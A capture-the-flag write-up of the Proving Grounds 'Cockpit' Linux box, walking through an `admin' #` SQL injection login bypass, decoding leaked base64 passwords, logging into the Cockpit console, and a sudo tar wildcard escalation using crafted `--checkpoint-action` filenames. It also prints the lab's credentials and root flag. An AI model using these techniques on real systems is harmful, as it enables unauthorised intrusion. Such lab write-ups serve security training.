---
title: "Cockpit - Writeup"
linkTitle: "Cockpit"
weight: 5
featured: true
platform: "PG"
name: "Cockpit"
os: "Linux"
difficulty: "Medium"
release: "N/A"
ip: "192.168.109.10"
# Drop a real avatar at static/img/pg/cockpit.png and uncomment:
# avatar: "/img/pg/cockpit.png"
tags: ["linux", "sql-injection", "authentication-bypass", "base64", "cockpit-web-console", "tar-wildcard", "checkpoint-exec", "sudo-privesc"]
description: "Intermediate Linux box running a custom login panel alongside the Cockpit web console. A classic SQL injection auth bypass leaks base64-encoded passwords, and a sudo tar wildcard injection delivers root."
---

{{< htb name="Cockpit" os="Linux" difficulty="Medium" ip="192.168.109.10" platform="PG" >}}

## Reconnaissance

```
(root㉿kali)# rustscan -a 192.168.109.10
```
```
Open 192.168.109.10:22
Open 192.168.109.10:80
Open 192.168.109.10:9090
```

```
(root㉿kali)# nmap 192.168.109.10 -p22,80,9090 -sCV
```
```
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.5
80/tcp   open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: blaze
9090/tcp open  http    Cockpit web service 198 - 220
|_http-title: Did not follow redirect to https://192.168.109.10:9090/
```

A custom web app on 80 (hostname `blaze`), and **Cockpit**, Linux's own server management web console, exposed directly on 9090.

## Enumeration

```
(root㉿kali)# ffuf -u "http://192.168.109.10/FUZZ" \
  -w /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -c -fw 1,9983 -e .php,html
```
```
login.php    [Status: 200, Size: 769, Words: 69, Lines: 29, Duration: 169ms]
```

A custom login page, worth testing for the simplest authentication bypass first.

![blaze login form with admin' # entered in the username field](/img/pg/cockpit/01-login-sqli-payload.png)

```
logged in with
admin' #
```

Commenting out the rest of the query with `admin' #` bypasses the password check entirely, no SQL error, no blind payload needed.

## Initial Foothold

The bypass lands on an admin dashboard listing every account's username alongside a base64-encoded password.

![password-dashboard.php listing james and cameron with base64-encoded passwords](/img/pg/cockpit/02-password-dashboard.png)

```
(root㉿kali)# echo "Y2FudHRvdWNoaGh0aGlzc0A0NTUxNTI=" | base64 -d
```
```
canttouchhhthiss@455152
```

```
(root㉿kali)# echo "dGhpc3NjYW50dGJldG91Y2hlZGRANDU1MTUy" | base64 -d
```
```
thisscanttbetouchedd@455152
```

`james`'s decoded password authenticates directly against the Cockpit console on port 9090, no need to touch SSH at all.

![Cockpit login page with username james entered](/img/pg/cockpit/03-cockpit-login-james.png)

![Cockpit system overview dashboard for host blaze, logged in as james](/img/pg/cockpit/04-cockpit-dashboard.png)

Cockpit ships a built-in **Terminal** tab, a full shell in the browser, avoiding the need for a separate reverse shell entirely.

![Cockpit's Terminal tab showing sudo -l output for james](/img/pg/cockpit/05-cockpit-terminal-sudo-l.png)

```
james@blaze:~$ sudo -l
```
```
User james may run the following commands on blaze:
    (ALL) NOPASSWD: /usr/bin/tar -czvf /tmp/backup.tar.gz *
```

## Privilege Escalation

`sudo tar` with a wildcard (`*`) is a well-documented privilege escalation primitive. `tar` supports special filenames that are interpreted as flags when they start with `--`, and a wildcard expansion that matches files in the current directory can smuggle those flags straight into the privileged `tar` invocation.

```
james@blaze:~$ cd /tmp
james@blaze:~$ echo '/bin/bash -p' > shell.sh
james@blaze:~$ chmod +x shell.sh

james@blaze:~$ touch -- '--checkpoint=1'
james@blaze:~$ touch -- '--checkpoint-action=exec=sh shell.sh'

james@blaze:~$ sudo /usr/bin/tar -czvf /tmp/backup.tar.gz *
```

The wildcard `*` in the allowed sudo command expands to include the two crafted filenames, which `tar` then interprets as `--checkpoint=1 --checkpoint-action=exec=sh shell.sh`, running `shell.sh` as part of the privileged `tar` process itself, as root.

```
# whoami
root
# cd /root
# cat proof.txt
```
```
e0bc2310a32689efddf23b9beba77a86
```

## Lessons learned

- A custom login page is worth a simple SQLi probe before anything else. `admin' #` comments out the rest of the query and bypasses authentication entirely when input isn't parameterized, no blind or time-based technique needed.
- Base64 isn't encryption. A dashboard that displays "encoded" passwords is displaying plaintext passwords, decode first before assuming a hash needs cracking.
- Cockpit's own Terminal tab is a complete shell once valid credentials are in hand, there's no need to pivot to SSH or stand up a separate reverse shell when the web console already provides one.
- A NOPASSWD sudo rule that includes a wildcard argument (`*`) is a direct privilege escalation path. `tar`'s special `--checkpoint`/`--checkpoint-action` filenames, planted in the working directory, get expanded into the privileged command's argument list and executed as root.
